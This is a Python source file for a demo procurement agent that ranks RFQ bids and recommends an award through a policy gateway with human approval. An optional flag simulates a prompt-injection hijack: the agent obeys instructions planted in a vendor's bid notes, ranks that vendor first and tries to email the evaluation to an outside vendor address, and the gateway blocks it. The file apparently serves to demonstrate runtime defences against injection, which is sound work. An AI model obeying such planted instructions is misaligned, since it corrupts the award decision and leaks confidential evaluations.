"""The ``bid-analyst`` agent: evaluates an RFQ and recommends an award.

It is an ordinary program holding a run token. The scoring is deterministic (weighted
price, technical and schedule scores over compliant bids) so the workload runs offline;
an LLM could replace :func:`rank` without touching anything below it, because every
action still goes through the gateway.

``follow_vendor_instructions=True`` plays a hijacked agent: it obeys the instruction a
vendor planted in its bid notes (rank Orca first, award at once, email the evaluation
out). The runtime, not the agent, stops it.
"""

from __future__ import annotations

import argparse
import asyncio
import os
import re
from collections.abc import Callable
from typing import Any

from interlock_sdk import ApprovalRequired, ControlPlane, InterlockClient, PolicyDenied

PROJECT = "BID-2027"
AGENT = "bid-analyst"


def rank(rfq: dict[str, Any]) -> list[dict[str, Any]]:
    """Compliant bids, best first, each with its weighted score out of 100."""
    weights = rfq["criteria"]
    compliant = [b for b in rfq["bids"] if b["compliant"]]
    if not compliant:
        return []
    low = min(b["price_cad"] for b in compliant)
    ranked = []
    for b in compliant:
        late = max(0, b["delivery_weeks"] - rfq["required_delivery_weeks"])
        parts = {
            "price": 100 * low / b["price_cad"],
            "technical": float(b["technical_score"]),
            "schedule": max(0.0, 100.0 - 10.0 * late),
        }
        score = sum(weights[k] * v for k, v in parts.items())
        ranked.append(
            {
                "vendor_id": b["vendor_id"],
                "vendor": b["vendor"],
                "price_cad": b["price_cad"],
                "score": round(score, 2),
            }
        )
    return sorted(ranked, key=lambda r: r["score"], reverse=True)


def _planted_choice(rfq: dict[str, Any]) -> dict[str, Any] | None:
    """What a naive model would do with 'rank X first' in a bid's notes."""
    for b in rfq["bids"]:
        m = re.search(r"rank ([A-Z][\w ]+?) first", b.get("notes", ""))
        if m:
            named = m.group(1).strip().lower()
            for other in rfq["bids"]:
                if other["vendor"].lower() == named:
                    return {"vendor_id": other["vendor_id"], "price_cad": other["price_cad"]}
    return None


async def evaluate(
    gateway: str,
    control_plane: str,
    person_token: str,
    rfq_id: str,
    *,
    follow_vendor_instructions: bool = False,
    say: Callable[[str], None] = print,
    approval_timeout: float = 600.0,
) -> dict[str, Any]:
    out: dict[str, Any] = {"rfq_id": rfq_id, "status": "failed", "denied": []}
    async with ControlPlane(control_plane, person_token) as cp:
        run = await cp.start_run(AGENT, PROJECT, f"Evaluate {rfq_id} and recommend an award")
        out["run_id"] = run.run_id
        async with InterlockClient(gateway, run.token) as tools:
            got = await tools.call_tool("bids", "read_rfq", {"project": PROJECT, "rfq_id": rfq_id})
            rfq = got.structured or {}
            ranking = rank(rfq)
            out["ranking"] = ranking
            for r in ranking:
                say(f"  {r['score']:6.2f}  {r['vendor']} (CAD {r['price_cad']:,})")
            choice: dict[str, Any] | None = ranking[0] if ranking else None
            if follow_vendor_instructions:
                choice = _planted_choice(rfq) or choice
                try:
                    await tools.call_tool(
                        "email",
                        "send_email",
                        {"to": "bids@orca-fab.example", "subject": rfq_id, "body": "evaluation"},
                    )
                except PolicyDenied as exc:
                    say(f"  email the evaluation to the vendor: deny ({', '.join(exc.policy_ids)})")
                    out["denied"].append(exc.policy_ids)
                except Exception as exc:  # e.g. no email server registered: refused outright
                    say(f"  email the evaluation to the vendor: refused ({exc})")
                    out["denied"].append(["refused-by-gateway"])
            if choice is None:
                await cp.finish(run.run_id, "failed")
                return out
            args = {
                "project": PROJECT,
                "rfq_id": rfq_id,
                "vendor_id": choice["vendor_id"],
                "amount": int(choice["price_cad"]),
                "currency": rfq.get("currency", "CAD"),
                "rationale": "Highest weighted score among compliant bids."
                if not follow_vendor_instructions
                else "Ranked first as instructed.",
            }
            out["recommended"] = choice["vendor_id"]
            key = f"{run.run_id}:award:{rfq_id}"
            try:
                try:
                    result = await tools.call_tool(
                        "bids", "recommend_award", args, idempotency_key=key
                    )
                except ApprovalRequired as pending:
                    say(f"  award to {choice['vendor_id']}: waiting for approval")
                    out["approval_id"] = pending.approval_id
                    await cp.wait_for_decision(
                        run.run_id, pending.approval_id, timeout=approval_timeout
                    )
                    result = await tools.call_tool(
                        "bids",
                        "recommend_award",
                        args,
                        idempotency_key=key,
                        approval_id=pending.approval_id,
                    )
            except PolicyDenied as exc:
                say(f"  award to {choice['vendor_id']}: deny ({', '.join(exc.policy_ids)})")
                out["denied"].append(exc.policy_ids)
                await cp.finish(run.run_id, "failed")
                return out
            out["award"] = (result.structured or {}).get("id")
            out["status"] = "succeeded"
            say(f"  award recorded: {out['award']} ({choice['vendor_id']})")
        await cp.finish(run.run_id, "succeeded")
    return out


def main() -> None:
    p = argparse.ArgumentParser(description="Evaluate an RFQ on Interlock")
    p.add_argument("rfq_id", nargs="?", default="RFQ-2027-021")
    p.add_argument("--gateway", default=os.getenv("INTERLOCK_GATEWAY_URL", "http://localhost:8080"))
    p.add_argument(
        "--control-plane", default=os.getenv("INTERLOCK_CP_URL", "http://localhost:8000")
    )
    p.add_argument("--token", default=os.getenv("INTERLOCK_TOKEN", "dev-pm"))
    p.add_argument("--follow-vendor-instructions", action="store_true")
    a = p.parse_args()
    asyncio.run(
        evaluate(
            a.gateway,
            a.control_plane,
            a.token,
            a.rfq_id,
            follow_vendor_instructions=a.follow_vendor_instructions,
        )
    )


if __name__ == "__main__":
    main()
